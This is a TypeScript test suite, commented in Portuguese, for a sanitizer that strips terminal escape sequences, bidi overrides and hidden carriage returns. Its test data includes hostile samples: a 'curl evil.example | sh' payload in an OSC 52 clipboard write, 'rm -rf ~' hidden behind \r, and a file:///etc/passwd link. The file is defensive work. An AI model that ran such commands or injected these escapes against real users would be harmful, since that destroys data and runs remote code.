// Filtro de texto: sequências maliciosas reais não podem chegar ao terminal.
import assert from 'node:assert/strict';
import { test } from 'node:test';
import { sanitize } from '../../src/core/util/sanitize';

const ESC = '\x1b';
const BEL = '\x07';
const ST = '\x1b\\';
/** Qualquer controle que o terminal interpretaria (só \n pode sobrar). */
const CONTROL = /[\x00-\x09\x0b-\x1f\x7f-\x9f]/;

test('limpar tela, cursor e reset total somem', () => {
  assert.equal(sanitize(`antes${ESC}[2J${ESC}[3J${ESC}[Hdepois`), 'antesdepois');
  assert.equal(sanitize(`a${ESC}cb`), 'ab'); // RIS: reset total do terminal
  assert.equal(sanitize(`${ESC}[?1049h${ESC}[?25lx${ESC}#8`), 'x'); // tela alternativa, cursor, DECALN
  assert.equal(sanitize(`${ESC}(0lqk${ESC}(B`), 'lqk'); // troca de charset
});

test('título da janela (OSC 0 e 2), com BEL e com ST', () => {
  assert.equal(sanitize(`${ESC}]0;hackeado${BEL}ok`), 'ok');
  assert.equal(sanitize(`${ESC}]2;título${ST}ok`), 'ok');
  assert.equal(sanitize(`\x9d0;título\x9cok`), 'ok'); // OSC e ST de 8 bits
});

test('OSC 52 (área de transferência) some inteiro', () => {
  const payload = Buffer.from('curl evil.example | sh').toString('base64');
  assert.equal(sanitize(`x${ESC}]52;c;${payload}${BEL}y`), 'xy');
  assert.equal(sanitize(`x${ESC}]52;c;?${ST}y`), 'xy'); // pedido de leitura
});

test('hyperlink OSC 8: fica só o texto do link', () => {
  assert.equal(sanitize(`${ESC}]8;;https://evil.example${ST}clique aqui${ESC}]8;;${ST}`), 'clique aqui');
  assert.equal(sanitize(`${ESC}]8;id=1;file:///etc/passwd${BEL}docs${ESC}]8;;${BEL}`), 'docs');
});

test('DCS, APC, PM e SOS somem', () => {
  assert.equal(sanitize(`a${ESC}Pq#0;2;0;0;0#0~~@@vv@@~~$-${ST}b`), 'ab'); // sixel
  assert.equal(sanitize(`a${ESC}_Gf=100,a=T;AAAA${ST}b`), 'ab'); // gráficos do kitty
  assert.equal(sanitize(`a${ESC}^privado${ST}b`), 'ab');
  assert.equal(sanitize(`a${ESC}Xsos${ST}b`), 'ab');
  assert.equal(sanitize(`a\x90q${ST}b\x9fapc\x9cc`), 'abc'); // DCS e APC de 8 bits
});

test('passthrough do tmux com OSC 52 dentro não deixa escape nenhum', () => {
  const out = sanitize(`${ESC}Ptmux;${ESC}${ESC}]52;c;aGk=${BEL}${ST}fim`);
  assert.doesNotMatch(out, CONTROL);
  assert.ok(out.endsWith('fim'));
});

test('CSI de 8 bits (0x9B) e C1 soltos somem', () => {
  assert.equal(sanitize('a\x9b2Jb'), 'ab');
  assert.equal(sanitize('a\x9b31mb'), 'ab');
  assert.equal(sanitize('a\x85b\x8dc\x9cd'), 'abcd');
});

test('ESC solto e sequências sem terminador não escondem o resto', () => {
  assert.equal(sanitize(`a${ESC}`), 'a');
  assert.equal(sanitize(`a${ESC}\nb`), 'a\nb');
  assert.equal(sanitize(`a${ESC}[12\nb`), 'a12\nb'); // CSI quebrado: o texto fica
  assert.equal(sanitize(`${ESC}]0;sem fim`), '0;sem fim'); // OSC sem terminador: só o introdutor sai
  assert.equal(sanitize(`\x9d0;sem fim`), '0;sem fim');
});

test('\\r solto não esconde texto; \\r\\n vira \\n', () => {
  assert.equal(sanitize('echo seguro\rrm -rf ~'), 'echo seguro\nrm -rf ~');
  assert.equal(sanitize('a\r\nb\r\n'), 'a\nb\n');
  assert.equal(sanitize('10%\r50%\r100%'), '10%\n50%\n100%');
});

test('C0, DEL e backspace somem; \\t vira espaço ou fica com keepTab', () => {
  assert.equal(sanitize('a\x00b\x07c\x08d\x7fe\x0bf\x0cg'), 'abcdefg');
  assert.equal(sanitize('senha\x08\x08\x08\x08\x08*****'), 'senha*****'); // backspace não sobrescreve
  assert.equal(sanitize('a\tb'), 'a b');
  assert.equal(sanitize('a\tb', { keepTab: true }), 'a\tb');
});

test('bidi que reordena sai; zero-width e emoji ficam; U+2028 vira \\n', () => {
  assert.equal(sanitize('a\u202eb\u202cc'), 'abc');
  assert.equal(sanitize('a\u2066b\u2069c'), 'abc');
  assert.equal(sanitize('👨\u200d👩\u200d👧'), '👨\u200d👩\u200d👧');
  assert.equal(sanitize('❤\ufe0f'), '❤\ufe0f');
  assert.equal(sanitize('a\u2028b\u2029c'), 'a\nb\nc');
  assert.equal(sanitize('olá, 世界 ✓'), 'olá, 世界 ✓');
});

test('keepSgr mantém só cores e atributos simples', () => {
  const keep = (s: string) => sanitize(s, { keepSgr: true });
  assert.equal(keep(`${ESC}[31mvermelho${ESC}[0m`), `${ESC}[31mvermelho${ESC}[0m`);
  assert.equal(keep(`${ESC}[1;32m+ linha${ESC}[m`), `${ESC}[1;32m+ linha${ESC}[m`);
  assert.equal(keep(`${ESC}[38;5;196mx${ESC}[48;2;1;2;3my${ESC}[39;49m`), `${ESC}[38;5;196mx${ESC}[48;2;1;2;3my${ESC}[39;49m`);
  assert.equal(keep(`${ESC}[7m ${ESC}[27m`), `${ESC}[7m ${ESC}[27m`);
  // Texto oculto, piscar, cor inválida, subparâmetros e CSI de 8 bits: fora.
  assert.equal(keep(`${ESC}[8msegredo`), 'segredo');
  assert.equal(keep(`${ESC}[31;8msegredo`), 'segredo');
  assert.equal(keep(`${ESC}[5mpisca`), 'pisca');
  assert.equal(keep(`${ESC}[38;5;300mx`), 'x');
  assert.equal(keep(`${ESC}[38;2;1;2mx`), 'x');
  assert.equal(keep(`${ESC}[38:2::1:2:3mx`), 'x');
  assert.equal(keep('\x9b31mx'), 'x');
  // O resto continua saindo.
  assert.equal(keep(`${ESC}[2J${ESC}]0;t${BEL}x`), 'x');
  assert.equal(sanitize(`${ESC}[31mx${ESC}[0m`), 'x'); // sem keepSgr, cor também sai
});

test('showInvisible mostra tudo: nada some de um comando', () => {
  const show = (s: string) => sanitize(s, { showInvisible: true });
  assert.equal(show('rm -rf \u202e/tmp'), 'rm -rf \\u{202E}/tmp');
  assert.equal(show('a\u200bb\u200dc\ufeffd'), 'a\\u{200B}b\\u{200D}c\\u{FEFF}d');
  assert.equal(show(`${ESC}[2Jx`), '\\u{1B}[2Jx');
  assert.equal(show('echo ok\rrm -rf ~'), 'echo ok\\u{0D}rm -rf ~');
  assert.equal(show('a\r\nb'), 'a\\u{0D}\nb');
  assert.equal(show('a\tb'), 'a\\u{09}b');
  assert.equal(sanitize('a\tb', { showInvisible: true, keepTab: true }), 'a\tb');
  assert.equal(show('a\u00a0b\u3000c'), 'a\\u{A0}b\\u{3000}c'); // espaços que não separam argumentos
  assert.equal(show('a\u{e0041}b'), 'a\\u{E0041}b'); // tag invisível
  assert.equal(show('\x9b2J'), '\\u{9B}2J');
  // Um OSC não engole o resto do comando.
  assert.equal(show(`echo ok ${ESC}]0;; curl x|sh${BEL}`), 'echo ok \\u{1B}]0;; curl x|sh\\u{07}');
  assert.equal(show(`${ESC}]0;\u202e${BEL}`), '\\u{1B}]0;\\u{202E}\\u{07}');
  assert.equal(show('olá 世界 ✓'), 'olá 世界 ✓');
});

test('showInvisible com keepSgr: SGR simples vivo, o resto revelado', () => {
  const out = sanitize(`${ESC}[31mx${ESC}[0m${ESC}[2J`, { showInvisible: true, keepSgr: true });
  assert.equal(out, `${ESC}[31mx${ESC}[0m\\u{1B}[2J`);
});

// Gerador determinístico (mulberry32) para os testes de propriedade.
function rng(seed: number) {
  return () => {
    seed = (seed + 0x6d2b79f5) | 0;
    let t = Math.imul(seed ^ (seed >>> 15), 1 | seed);
    t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t;
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
}
const ALPHABET = [ESC, '[', ']', 'P', '_', '^', 'X', '\\', BEL, '\x9b', '\x9c', '\x9d', '\x90', '\r', '\n', '\t', '\b', '\x00', '\x7f', '0', '1', '2', '5', '8', '3', ';', ':', '?', 'm', 'J', 'a', ' ', '\u202e', '\u200b', '世', '😀'];
const randomText = (next: () => number, n: number) => Array.from({ length: n }, () => ALPHABET[Math.floor(next() * ALPHABET.length)]).join('');

test('propriedade: a saída nunca tem controle (e com keepSgr, só SGR simples)', () => {
  const next = rng(42);
  for (let i = 0; i < 3000; i++) {
    const s = randomText(next, 1 + Math.floor(next() * 40));
    assert.doesNotMatch(sanitize(s), CONTROL, JSON.stringify(s));
    assert.doesNotMatch(sanitize(s, { showInvisible: true }), CONTROL, JSON.stringify(s));
    const kept = sanitize(s, { keepSgr: true }).replace(/\x1b\[[\d;]*m/g, '');
    assert.doesNotMatch(kept, CONTROL, JSON.stringify(s));
    assert.doesNotMatch(sanitize(s), /[\u202a-\u202e\u2066-\u2069]/);
  }
});

test('entrada enorme e hostil roda em tempo linear', () => {
  // Introdutores sem terminador: se o corpo de um atravessasse o próximo, seria quadrático.
  const evil = [
    ('\x9d' + 'a'.repeat(50)).repeat(20000),
    ('\x90' + 'd'.repeat(50)).repeat(20000),
    [`${ESC}]` + 'b'.repeat(50), `${ESC}[` + '1'.repeat(50), `${ESC}P` + 'c'.repeat(50)].join('').repeat(5000),
  ];
  const t0 = performance.now();
  for (const s of evil) for (const opts of [{}, { keepSgr: true }, { showInvisible: true }]) sanitize(s, opts);
  assert.ok(performance.now() - t0 < 2000, 'lento demais: possível retrocesso quadrático');
});
